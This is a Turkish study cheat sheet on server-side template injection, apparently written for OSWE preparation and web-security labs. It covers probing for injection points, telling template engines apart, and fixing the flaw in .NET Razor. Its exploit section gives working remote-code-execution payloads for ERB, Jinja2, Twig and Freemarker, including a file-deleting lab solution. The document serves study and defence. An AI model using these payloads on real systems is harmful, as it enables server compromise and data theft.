# SSTI (Server-Side Template Injection) Cheat Sheet (OSWE odaklı + .NET)

> **Kural:** Kullanıcı input'u template'in İÇİNE (kod olarak) gömülürse → template syntax enjekte et → sunucuda çalışır → RCE. Injection noktasını **bilmezsin, test edersin**: her reflection noktasına probe serp.

---

## 0. Tanım
Template engine (Jinja2, Twig, Freemarker, ERB, Razor...) template'i veriyle doldurup render eder. Input **veri** olarak değil **template kodu** olarak geçerse → SSTI. Sonuç: dosya okuma/yazma, bilgi sızdırma, RCE.

---

## 1. Injection noktasını bulma (metodoloji — "nereden bilirim")
**Bilmezsin, test edersin.** Verinin/input'un yansıdığı HER yere probe serp:
- İsim/email alanları ("Welcome {name}"), hata mesajları, preview/özelleştirme, email template, out-of-stock/custom mesaj, URL parametreleri
- Her reflection = template injection adayı

> **Basic lab'da:** out-of-stock ürün → 302 → `/?message=...`. `message` parametresi sayfaya yansıyordu → aday → probe → SSTI.

---

## 2. Detect (tespit)
Matematik probe'u enjekte et, değerlendiriliyor mu bak:
```
${7*7}    {{7*7}}    <%= 7*7 %>    #{7*7}    ${{7*7}}
```
- **49** görürsen → SSTI (+ hangi syntax çalıştı → engine'i söyler)
- Polyglot (hata tetikler): `${{<%[%'"}}%\`

---

## 3. Identify (hangi engine) — decision tree
| Syntax → sonuç | Engine |
|----------------|--------|
| `{{7*7}}`→49, `${7*7}`→literal | **Jinja2 / Twig** (Python/PHP) |
| `${7*7}`→49 | **Freemarker / Velocity** (Java) |
| `<%= 7*7 %>`→49 | **ERB** (Ruby) |
| `#{7*7}`→49 | **Thymeleaf / Ruby** |
| `@(7*7)` | **Razor** (.NET) |
- Hata/stack trace'teki sınıf adları da engine'i ele verir
- Jinja2 vs Twig ayrımı: `{{7*'7'}}` → `7777777` (Jinja2) vs `49` (Twig)

---

## 4. Exploit (engine'e göre)

### ERB (Ruby)
```ruby
<%= system("rm /home/carlos/morale.txt") %>
<%= File.delete("/home/carlos/morale.txt") %>
<%= `id` %>
```
⚠️ Ruby syntax: path tırnak İÇİNDE → `("/home/...")`, `(/"home` değil (regex sanılır).

> **Basic lab çözümü:** `message=<%= system("rm /home/carlos/morale.txt") %>` (URL-encode).

### Jinja2 (Python)
```
{{ ''.__class__.__mro__[1].__subclasses__() }}   # sınıf enumerate
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ config.items() }}   # bilgi sızdırma
```

### Twig (PHP)
```
{{ _self.env.registerUndefinedFilterCallback("system") }}{{ _self.env.getFilter("id") }}
```

### Freemarker (Java)
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
```

---

## 5. Lab türleri
- **Basic:** input çıktı context'inde → direkt `<%= %>` / `{{ }}`
- **Code context:** input zaten bir template ifadesinin İÇİNDE (örn. `{{greeting}}`) → önce **breakout** (ifadeyi kapat), sonra kendi kodunu yaz. Örn. Jinja2: `${7/0}` yerine `}}{{payload}}` mantığı.
- **Using documentation ⭐:** engine'i tanı → resmi dokümanı oku → RCE/dosya metodunu bul. Asıl metodoloji.
- **Information disclosure via user-supplied objects:** template'e geçen objeleri enumerate et (`{{config}}`, `{{self}}`) → secret/API key sızdır.

---

## 6. .NET / Razor açısı (mülakat)
- **RazorEngine / `Razor.Parse(userInput)`** ile kullanıcı input'u template olarak compile edilirse → SSTI → `@{ C# kodu }` çalışır → RCE.
- Razor syntax: `@(7*7)`, `@{ ... }`.
- **Fix:** Kullanıcı input'unu **asla template olarak derleme**. Sadece **model/veri** olarak geçir (`@Model.Name` güvenli; `Razor.Parse(userControlledTemplate)` tehlikeli). Dinamik template gerekiyorsa sandbox/allowlist.

**Mülakat cümlesi:** *"SSTI, kullanıcı input'u template'e kod olarak gömülünce olur — XSS client-side, SSTI server-side ve RCE'ye gider. Tespit: 7*7 probe'u, 49 dönerse injection. .NET'te RazorEngine ile kullanıcı template compile etmek klasik sebep; fix: input'u template değil veri olarak geçir."*

---

## 7. Metodoloji
1. Her reflection noktasına probe serp (`${7*7}`, `{{7*7}}`, `<%=7*7%>`, polyglot)
2. 49 veya hata → SSTI var
3. Hangi syntax çalıştı + hata mesajı → engine identify
4. Engine dokümanı → dosya/komut/obje metodunu bul → exploit
5. Önce bilgi sızdır (objeler), sonra RCE

---

## Çözülen lab'lar
- Basic server-side template injection (ERB, `message` param, `system`/`File.delete`)

## Sıradaki
- [ ] SSTI using documentation (engine docs → RCE) ⭐
- [ ] SSTI with information disclosure via user-supplied objects ⭐
- [ ] Basic SSTI (code context) — breakout
- [ ] (ops.) unknown language / sandboxed / custom exploit